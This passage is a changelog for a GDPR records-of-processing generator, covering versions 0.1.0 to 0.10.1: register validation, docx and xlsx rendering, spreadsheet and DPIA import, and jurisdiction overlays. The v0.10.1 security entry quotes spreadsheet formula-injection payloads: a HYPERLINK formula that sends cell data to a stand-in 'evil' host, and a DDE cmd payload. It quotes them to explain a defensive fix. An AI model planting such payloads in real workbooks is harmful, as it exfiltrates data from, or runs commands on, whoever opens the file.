twice is idempotent; and a 300-activity / 40-vendor register validates in ~0.5s and renders both
formats in ~4s with all rows intact. Suite to 63 named checks.

### v0.10.1
Security fix (CWE-1236 — spreadsheet formula injection), found by the branch security review and
confirmed by exploit before fixing. `render_xlsx` wrote semi-trusted register values (activity
names, purposes, vendor names, gap text) straight into worksheet cells, and openpyxl stores any
string beginning with `=` as a live formula — so a pasted vendor blurb like
`=HYPERLINK("https://evil/x?d="&A1,"CRM")` or a `=cmd|...` DDE payload would execute or
exfiltrate when a DPO or regulator opened the rendered workbook in Excel. The docx path escapes
into text runs and was never affected — the xlsx path is new in v0.10.0, so no earlier release
was exposed. Fix: a central `_xlsx_safe` neutralizer apostrophe-guards any cell text beginning
with `=`, `+`, `-`, `@`, tab or CR/LF (Excel's own literal-text escape, not displayed), routed
through every cell write in `render_xlsx`; the Security Posture's "values are data, never
executed" invariant now holds for the workbook too. Pinned by the new
`xlsx-formula-injection-neutralized` check (no cell may carry `data_type='f'`; the payload must
survive as text so the record is not silently altered). Suite to 62 named checks.

### v0.10.0
Scale-and-coverage release: the four things a *large* register needs (spreadsheet in, spreadsheet
out, shared vendors, change tracking), six new jurisdiction overlays, a primary-source
verification pass, and CI.

**Spreadsheet render.** `build_ropa.py --format docx|xlsx|both` renders one workbook per entity —
a Record cover sheet, one sheet per role with one activity per row (columns matching the docx
record field for field, mechanisms humanized, vendor references resolved), and an Open questions
sheet. The AI-draft/not-legal-advice notice is pinned in the workbook exactly as in the docx.
A written workbook that openpyxl cannot reopen exits 2, mirroring the docx OOXML gate.

**Spreadsheet import.** New `scripts/import_xlsx.py` migrates existing spreadsheet RoPAs (the
common starting state — the ICO and CNIL templates are spreadsheets) into schema v1:
`--template` writes the canonical header layout (canonical slugs or common human headers both
map); multi-value cells split on ";"/newlines; `[art9]`/`[art10]` suffixes carry the
special-category flag; `Destination: mechanism[+mechanism]` transfer cells; recipients named in
`third_country_recipients` get `true`, all others the explicit value `unknown` — the sheet's
silence is a gap to surface, never a fact. A cell outside the mechanism vocabulary or a
malformed date is a clean exit-1 refusal (never a guess). Merging into an existing register runs
the house conflict gate: disagreement with a non-`unknown` value is exit 3 with a diff and
nothing written, resolved only by `--prefer register|sheet` after the user decides; `--out` must
differ from `--into`; the merged register is re-validated in-process.

**Vendors registry.** A large register repeats the same processor across dozens of activities,
and the copies drift. New top-level `vendors:` mapping states each shared recipient once
(`name`, `third_country`, optional `contact`/`docs`); activities reference `{vendor: slug}`
(plus an optional `note`). The registry is authoritative: dangling references and local
overrides are exit-1 errors; transfer coherence and rendering resolve through it; a vendor's
`unknown` third-country flag surfaces as one open question, humanized to the vendor's name, only
in records whose activities reference it. Schema v1 additive.

**Register diff.** New `scripts/diff_register.py OLD NEW` answers "what changed since the last
rendered record?" in register vocabulary — entity fields, jurisdictions, vendors, activities
added/removed, and field-level old → new pairs keyed by activity id. `--json` for machines;
`--exit-code` exits 4 on differences (distinct from the validator's 1/3 so a diff can never be
mistaken for a validation failure).

**Review cadence.** Voluntary `owner`, `last_reviewed`, `review_due` activity fields (ICO
documentation guidance: data mapping with assigned owners and regular review). Malformed dates
exit 1; a past `review_due` draws a counsel-side staleness warning naming the owner. YAML-only —
the producible record never carries them.

**Validator tightenings.** Transfer coherence is now watched in both directions: the existing
exit-3 gate (third-country recipient, no transfer) is joined by a counsel-side mirror warning
(transfers recorded, no third-country-flagged recipient — usually a missed flag under the EDPB
05/2021 criteria, or a stale entry). And `transfers[].recipient` links must land on a real
recipient of the activity (by name or vendor slug) — a typo'd link previously rendered a
"covers: …" line pointing at nothing; now it exits 1.

**Render navigation.** Multi-activity records open with an index table (section, activity, role,
status); `--activity id[,id]` renders a named subset for reviews and per-team extracts (unknown
ids exit 1; the partial render is announced in stdout and counts in the delivery summary).

**Jurisdiction overlays 2 → 8.** Six new modules on the fixed skeleton, researched 2026-08-19
(all `[web search — verify]` — official portals were unreachable from the build environment;
each module opens with a sourcing-status banner and carries per-claim tags): `tr-kvkk` (VERBIS —
a public registration duty fed by an internal inventory; Board-movable thresholds under a
volatility banner; per-purpose retention maxima declared publicly), `sa-pdpl` (statutory records
duty, record kept processing-duration + 5 years, produced to SDAIA on request; no small-entity
relief; KSA transfer vocabulary; volatility banner while the 2025 Implementing-Regulation
consultation is unresolved), `th-pdpa` (ss. 39–40 with the rejected-requests log and
data-subject inspectability; employee- or revenue-based SME exemption with GDPR-like
disqualifiers), `za-popia` (s. 17 documentation living in the *public* PAIA manual — the
opposite production posture from Art. 30(4); no exemption since 2022; s. 72's own transfer
grounds; juristic persons are data subjects), and two mandate-negating modules that exist so the
skill never claims a duty that does not exist: `cn-pipl` (no general register — event-driven
PIPIA/sharing records with 3-year clocks, volume-based thresholds) and `ca-qc-law25` (no RoPA
mandate — the mandatory register is the s. 3.8 incident log; s. 17 out-of-Québec assessments).
The regression suite's overlay checks now iterate the `REGIMES` registry dynamically, so a
registry entry without its module file fails the suite.

**Guidance re-verified against full text.** The four guidance-register sources were verified
against fetched full-text mirrors of the official documents (GitHub-hosted extractions; primary
domains unreachable from the build environment — the new `[fetched — mirror 2026-08-19]` tag
says exactly that). 13 of 15 encoded claims confirmed verbatim; two corrected: the WP29 paper's
express encouragement to keep records is aimed at supervisory authorities (the skill no longer
attributes its keep-the-register recommendation to WP29), and EDPB 2/2018's occasional limit
binds the Recital 111 derogations rather than all of Art. 49 (the validator's art49 warning text
softened accordingly). Also folded in: the 05/2021 v2.0 "provided the three criteria are met"
proviso, the dropped v1.0 "own initiative" phrase, the cookies footnote, the intra-group
nuance, and the ICO Sch. 1 appropriate-policy-document "must".

**CI.** `.github/workflows/regression.yml` runs the suite on every push and pull request (the
external docx OOXML validator is absent in CI; the suite reports that check SKIPPED and still
hard-fails on real breakage). Suite 45 → 61 named checks. Schema v1, exit codes 1/3/2 and
disclaimers unchanged; new exit 4 exists only behind `diff_register.py --exit-code`. Roadmap:
v0.11 `ropaExport`.

### v0.9.0
Seed-library expansion, 11 → 20 seeds, harvested from the source pools the catalog already named.
Four new seeds are shaped on EDPS public-register records surfaced during this harvest:
`newsletter-communications` (record no. 47, "Quick News for DPOs" — grounded purposes, subjects and
categories: email addresses of subscribers who requested the list; retention ships `unknown`),
`visitor-access` (record/notice no. 38 — grounded purposes and the 1-year visit-record retention,
extendable for investigations; identity-document capture flagged as site-policy-dependent),
`infosec-incidents` (record no. 50 — grounded purposes: incident investigation and security
awareness; the source's CERT-EU processor generalised to a security-operations provider, with a
recital-49 legitimate-interest basis to confirm and an Art. 6(1)(c) note where NIS2 implementing
law applies), and `social-media-pages` (records no. 54 and no. 71 — the EDPS treats platforms as
separate controllers for their own processing; the catalog carries the CJEU C-210/16
(Wirtschaftsakademie) probe for page-insights joint controllership and any Art. 26 arrangement).
Five pattern seeds round out coverage gaps: `dsr-handling` (Arts. 12-22 case handling with
verification-data minimisation baked into the retention criteria), `finance-accounting` (AP/AR
with the sole-trader caveat), `sickness-absence` (the library's first art9 seed — Art. 9(2)(b)
basis with the DPA 2018 Sch. 1 Part 1 para 1 note where UK, and an occupational-health
controller-or-processor probe), `hr-training`, and `it-msp-processor` (processor-side sibling of
`saas-hosting-processor`: client-owned systems vs own-platform hosting, both may apply to one
entity). All honesty rules unchanged and automatically enforced — the regression suite's two seed
checks lint and instantiate the whole library dynamically, so the suite stays at 45 named checks.
Schema v1, validator gates, and rendered output unchanged. Roadmap shifts by one: v0.10 xlsx
render; v0.11 `ropaExport`.

### v0.8.2
Recipient-gap humanization, prompted by an end-to-end test of v0.8.1 on a hypothetical UK
accounting-firm register. Recipient-level gaps in the Open Questions section now render
"recipient <name> — third-country status" (or "recipient <name> — <field>" for other leaves)
instead of the index-based `recipients[0].third_country`, completing the humanization family:
transfer gaps by destination, recipient gaps by name, entity gaps by row label. This is the
most common gap shape for seeded registers, whose vendor `third_country` flags ship as the
explicit value `unknown`. Schema v1, validator gates, exit codes and disclaimers unchanged;
suite stays at 45 named checks — the render-polish check (now
`render-polish-humanized-gaps-retention-status`) gains the recipient-gap assertions.

### v0.8.1
Render-polish patch from an end-to-end review of the report pipeline; schema v1, validator gates,
exit codes and disclaimers unchanged. Three readability fixes to the rendered record, all in the
open-questions and per-activity tables: entity-level gaps now humanize to the record's own row
labels ("entity: Data Protection Officer" instead of the raw YAML path `entity.dpo`), matching
the destination-based humanization activity transfer gaps already had; an unknown retention limit
alongside stated criteria renders "Limit unknown — open question; Criteria: …" instead of chaining
three em-dashes; and a non-active status renders capitalized ("Planned", "Retired"). Suite to 45
named checks: one new render-polish check pins all three fixes, and the render-hygiene check's
status assertion follows the capitalization.

### v0.8.0
Seed-library release. New `references/seed-library/` holding 11 schema-v1 activity seeds
harvested from published records of processing activities, so Init produces citation-backed
drafts instead of blank scaffolds: EDPB website record EDPB-0009 (March 2024; Matomo-based
analytics with masked IP, consent records, 13-month analytics / 6-month consent-cookie
retention pattern) and EDPB stakeholder-events record EDPB-18 (February 2026), EDPS records
57 (corporate credit cards → staff expenses) and 58 (Webex → videoconferencing), and
ICO/CNIL template patterns plus university registers for payroll, recruitment, B2B CRM,
CCTV, customer support, whistleblowing (Art. 10 flag with a Directive (EU) 2019/1937 basis),
and a processor-side SaaS-hosting seed using the controllers-by-reference pattern. Every
seed carries `source` and `citation`; the catalog records per-seed grounding (grounded
values are the source organisation's published facts — defaults to confirm, never facts
about the user's processing) and translates Regulation 2018/1725 bases to the GDPR spine.
SKILL.md Step 0 gains the Init-from-seeds path with honesty rules pinned by two new
regression checks: seeds keep `provenance: assumed`, entity-specific leaves (`toms`, most
retention limits, vendor `third_country` flags) stay the explicit value `unknown`, and
every seed used is named in the delivery summary. Catalog caveats flag the separate-
controllership nuance in both EDPS sources (AirPlus and EDPS/EP split controllership) and
the hr-recruitment id shared with the example register. Schema v1, validator gates, and
rendered output unchanged. Suite to 44 named checks. Roadmap shifts by one: v0.9 xlsx
render; v0.10 `ropaExport`.

### v0.7.0
Jurisdiction-overlay architecture, adopted wholesale from the dpia-generator's proven module
pattern. Regimes with an Art. 30 analog are now covered by per-regime modules in
`references/jurisdictions/`, each on a fixed skeleton: instrument and duty, who keeps the record,
content crosswalk against the GDPR-spine field set, the derogation screen that replaces the
Art. 30(5) screen for that regime, transfer-instrument and mechanism-slug vocabulary caveats,
production posture, a divergence-that-changes-the-record table, and tagged source notes. The
register still always records on the GDPR spine — the modules carry what differs and what the
delivery summary must say.

Two modules ship, their statutory anchors corroborated by web search on 2026-08-10 and tagged per
house convention. `br-lgpd` (LGPD Art. 37): the records duty binds controller and operator and
singles out legitimate-interest processing, so the spine's voluntary `lawful_basis` field is
effectively required for LGPD-scope entries (in Art. 7/11 vocabulary, never the transplanted
Art. 6 label); the ANPD small-agents regime (Res. CD/ANPD nº 2/2022) is a simplification, never
an exemption; GDPR mechanism slugs do not name LGPD transfer instruments (Brazilian SCCs go in
`docs`; the resolution number stays uncited until fetched); volatility banner while the ANPD
agenda is active. `ch-fadp` (revFADP Art. 12): the DPO/OPDA Art. 24 exemption (<250 employees +
low risk, defeated only by large-scale sensitive data or high-risk profiling) is materially
broader than Art. 30(5), so the screen's answer can genuinely differ per regime; the Federal
Council's adequacy list governs, including the Swiss–US DPF since 2024-09-15 (`dpf` on a Swiss
leg requires the Swiss extension); `dpo` maps to the voluntary Art. 10 advisor, `idta`/
`uk-addendum` have no Swiss meaning.

Mechanically: `validate_register.py` gains the `REGIMES` registry — overlay codes validate with a
counsel-side warning that routes to the module file (never rendered), unknown codes still exit 1
(the coverage fallback is unchanged: never silently pretend coverage), and rendered records
humanize regime labels from the registry ("Brazil LGPD (Art. 37)", never a raw code). Schema v1
additive only; suite to 42 named checks (overlay acceptance, module-routing warning against the
files actually shipped, humanized rendering, uncovered-code rejection re-pinned on a module-less
code). Roadmap shifts: v0.8 xlsx render; v0.9 `ropaExport`.

### v0.6.0
Scripted DPIA import, built against the dpia-generator's JSON builder manifest (the schema
documented in that skill's `scripts/build_dpia.js` header). `scripts/import_dpia.py` imports the
manifest's structured fields and derives everything else in `dpia_ref` the way the DPIA builder
itself does — computed from the risk register's likelihood × severity scores through the same 3×3
matrix mapping, never trusted as asserted: the filename follows the builder's convention (docTitle
initials + sanitized system name + date, or `outputFilename`), the residual summary counts derived
ratings and names the High rows, and `art36` is tri-state (`true` / `false` / `"conditional"`,
where every High residual falls below High post-mitigation — the dpia-generator's v4.0 conditional
consultation pathway, which the mapping table previously flattened to a boolean). A manifest whose
declared `regulatorConclusions`/`art36` contradicts its own risk register is refused (exit 3):
internally incoherent DPIAs get fixed, not imported.

Two rules that were previously model discipline are now exit codes. The import-conflict gate is
mechanical: an existing entry whose mapped values disagree with the manifest stops the run with a
diff and nothing written; after the user decides which source governs, `--prefer
register|manifest` resolves in that direction and records the resolution. And SKILL.md's opening
promise that the record "must not contradict a DPIA on the same activity" gains enforcement:
`--check` compares an existing entry's `dpia_ref` against the manifest read-only, exit 3 on
contradiction. The script never mutates the register in place (`--out` must differ), re-validates
the merged register in-process, scaffolds missing activities with explicit `unknown` mandatory
fields (`--role`, status defaults to `planned`), tags written fields `imported:dpia`, and warns
counsel-side when the DPIA covers regimes the register does not declare. Narrative Art. 30 facts
(purposes, subjects, recipients, retention, transfers) remain model-mapped — the mapping table in
`references/register-schema.md` now splits script-covered rows from manual rows. Schema v1
unchanged; suite to 39 named checks. Roadmap shifts: v0.7 jurisdiction overlays (LGPD Art. 37,
revFADP Art. 12); v0.8 xlsx render; v0.9 `ropaExport`.

### v0.5.0
Render-polish and transfer-expressiveness release, driven by end-to-end testing with realistic
multinational registers (global HR/payroll with intra-group transfers, marketing/CRM with Art. 49
reliance, shared-services processor with multi-country sub-processor chains). Schema v1 with
additive changes only; validator exit codes and disclaimer text unchanged.

The producible record now names the transfer instruments instead of printing vocabulary slugs:
"mechanism: sccs" becomes "Standard Contractual Clauses (Art. 46(2)(c))", "dpf" becomes "EU–US
Data Privacy Framework (Art. 45 adequacy)", "art49-*" becomes "Art. 49 derogation (…)" — the YAML
keeps the slugs. For multinationals running one register across EU and UK GDPR, `mechanism` may
now be a list where a single destination rests on several instruments (`[sccs, uk-addendum]`),
rendered joined with "+". A new optional `recipient` key on each transfer entry names the
`recipients[]` entries the safeguard covers, rendered inline as "covers: …", so registers with
many third-country vendors stay unambiguous. Open-question paths for transfers humanize to the
destination ("customer-support: transfer to India — mechanism") instead of a list index. The
transfer-coherence contradiction now teaches the escape hatch (record the entry with
`mechanism: unknown` — an open question, not a block) instead of only demanding an entry.
Rendering onto an existing same-named file prints "note: overwriting existing …" instead of
silently replacing it. SKILL.md's intake step warns about the YAML flow-list comma pitfall
(`[Ingestion, storage and backup]` silently splits into two items). Regression suite to 31 named
checks: mechanism lists (accepted / bad element rejected), recipient-key type enforcement, the
humanized render (labels, "covers", gap paths, no raw slugs), and the overwrite note. Roadmap
shifts by one: v0.6 `import_dpia.py`; v0.7 jurisdiction overlays + xlsx; v0.8 `ropaExport`.

### v0.4.1
Robustness patch from a security/usability review; schema v1, rendered output, and disclaimer
text unchanged. Malformed register shapes that previously crashed with a raw traceback now fail
as clean validation errors: a non-list `transfers` value (e.g. a bare string or a single mapping
not wrapped in a list) is rejected with exit 1 instead of crashing the renderer, and a
non-mapping `field_provenance` is rejected with exit 1 instead of crashing the validator (which
also broke `--json` consumers — a crash emitted no JSON at all). The vague-retention coherence
gate no longer false-positives on concrete limits that merely contain a vague word: "7 years
after contract end, as necessary to satisfy tax-law record duties" now validates, while "as long
as necessary" alone still exits 3. The renderer's `_transfers` gained a defense-in-depth
type check. The regression suite accepts the builder's deliberate skip-with-warning path when
the external docx OOXML validator cannot launch in the environment (previously the suite
hard-failed on a missing `defusedxml` in the *validator's* install, making a green suite
unachievable through no fault of this skill; the check reports SKIPPED and still hard-fails on
genuine rejections), and every mutation case now also asserts no traceback reached stderr. A
relative `--outdir` (e.g. `out/`) no longer hard-fails OOXML validation with a spurious
"does not exist" exit 2 — output paths are resolved absolute before being handed to the
validator subprocess, which runs from the validator's own directory. New `requirements.txt`
and a README quick start. Suite to 26 named checks.

### v0.4.0
Disclaimer and robustness release. Every rendered record now carries "not legal advice" at all
three self-identification points — the page footer, the cover line, and the Section 4 adoption
block (which now reads "not adopted until a human reviews and signs it") — and the README's short
disclaimer is replaced with the ecosystem's standard verbatim disclaimer block (per
`legal-readme-disclaimer`), placed immediately after the opening description. SKILL.md's delivery
summary now closes with a standing one-line disclaimer in chat. Robustness: `build_ropa.py` no
longer string-matches tracebacks to detect a broken docx validator (the old heuristic misread
`ModuleNotFoundError:` as a document rejection, hard-failing the build when the validator merely
could not launch); it probes the validator once with `--help` and skips with a warning when the
validator cannot run, while genuine validation rejections still exit 2. Regression suite to 22
named checks: the disclaimer text is now pinned in both rendered records. Schema v1, validator
behaviour, and exit codes unchanged. Roadmap shifts by one: v0.5 `import_dpia.py`; v0.6
jurisdiction overlays (LGPD Art. 37, revFADP Art. 12) + xlsx render; v0.7 `ropaExport`.

### v0.3.0
Regulatory-guidance and hardening release. `references/guidance.md` records the sources now encoded:
WP29's 19 April 2018 position paper on Art. 30(5) (the three exceptions are alternative; "occasional"
excludes anything in the regular course of business; a partial derogation still covers the triggering
activities) drives the Step 1 screen; EDPB Guidelines 2/2018 drives a new counsel-side validator
warning whenever a transfer rests on an `art49-*` derogation — flagged in chat and `--json`, never in
the producible record; EDPB Guidelines 05/2021 (final v2.0, 14 Feb 2023) fixes the transfer
definition behind `third_country` flagging (remote access and third-country cloud storage count;
purely internal same-controller access does not); ICO documentation guidance adds the voluntary
`data_source` field and the DPA 2018 Schedule 1 note for UK special-category entries. Security pass
per the posture section above: size cap, string-type enforcement on the filename-seeding field, slug
fallback, warnings in the JSON report. Schema v1 unchanged (additive optional field only); suite to
21 named checks.

### v0.2.0
Lightweight-record pass. The rendered record now carries only what Art. 30 materially requires plus the
open-questions and adoption apparatus: DPIA references cite existence only (file + date) because a
producible Art. 30(4) record should not volunteer screen conclusions, residual ratings or Art. 36 status
— those live in the DPIA and the register YAML; retired activities stay in the register as history but
leave the rendered record unless `--include-retired`; the always-"active" status row and the redundant
per-activity provenance row are gone (entry-level assumed provenance is one Open Questions note;
per-field overrides still tag inline); open-question paths are keyed by activity id. New `--strict`
render flag refuses output while gaps remain, for submission-ready runs. Schema guidance corrected on
Art. 30(2)(a): controllers are named, by reference to an authoritative list where inlining is
impractical — never a bare category. Register schema v1 unchanged; regression suite to 17 named checks.

### v0.1.0
Baseline release. Schema v1 with role-scoped mandatory fields (Art. 30(1)(b)–(g) / 30(2)(a)–(d)),
provenance vocabulary (`stated` / `assumed` / `imported:SOURCE`), explicit-`unknown` gap handling,
transfer-coherence and retention-criteria contradictions as exit 3, per-entity file convention with no
customer auto-pairing, producible (no-privilege) rendering posture with DPO adoption block, and the
manual DPIA→register mapping with an import-conflict gate. Roadmap: v0.2 scripted `import_dpia.py`,
v0.3 jurisdiction overlays (LGPD Art. 37, revFADP Art. 12) + xlsx render, v0.4 `ropaExport` fragment
emitted by dpia-generator against `references/ropa-fragment-schema.yaml`.
